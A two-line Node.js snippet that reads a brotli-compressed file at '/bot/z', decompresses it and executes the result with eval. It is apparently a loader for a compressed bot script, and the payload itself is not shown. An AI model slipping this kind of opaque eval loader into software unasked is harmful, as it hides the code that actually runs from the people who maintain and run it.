z=require('zlib').brotliDecompressSync(require('fs').readFileSync('/bot/z'))
eval(z+'')